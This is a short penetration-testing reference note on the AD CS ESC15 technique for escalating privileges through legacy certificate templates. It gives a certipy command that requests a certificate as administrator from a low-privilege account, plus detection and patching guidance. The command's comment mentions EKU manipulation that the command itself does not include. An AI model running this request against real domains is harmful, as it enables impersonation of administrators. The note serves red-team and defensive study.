---
note_id: AD-4C-09
title: "AD CS ESC15 (legacy template application policy)"
type: technique
phase: privesc
mitre: [T1649]
impact_tier: standard
state_modifying: false
tools: [certipy, certify]
canvas_node_id: fa2c1b7b1c22
tags: [active-directory, technique, phase/privesc, mitre/T1649]
---

# AD CS ESC15 (legacy template application policy)

**MITRE:** `T1649`  |  **Phase:** `privesc`  |  **Tools:** `certipy`, `certify`
> **Detection:** Inventory schema-version-1 templates and compare issued application-policy extensions with the template's intended purpose.

---

### Affected object / attribute
**`msPKI-Template-Schema-Version = 1`** templates + low-priv enrolment on unpatched CAs.

### Concept (deep)
**Schema version 1** templates allow **EKU manipulation** in the CSR (“EKUwu”) → add Client Auth/Any Purpose to a template that should not have it.

### Commands
```bash
# ── Request with manipulated EKUs ────────────────────────────────────
certipy req -u lowpriv@corp.local -p 'Password123!' \
  -ca CORP-CA -template V1Template \
  -upn administrator@corp.local
```

### Detection
**4886** where **request EKUs ≠ template EKUs**; patch the CA; restrict v1 templates.

---

## Connections
- **Parent MOC:** [[04c - AD CS Exploitation Pipeline]]
- **Tools Used:** [[Certipy]], [[Certify]]
- **Visual Map:** [[AD.canvas]]
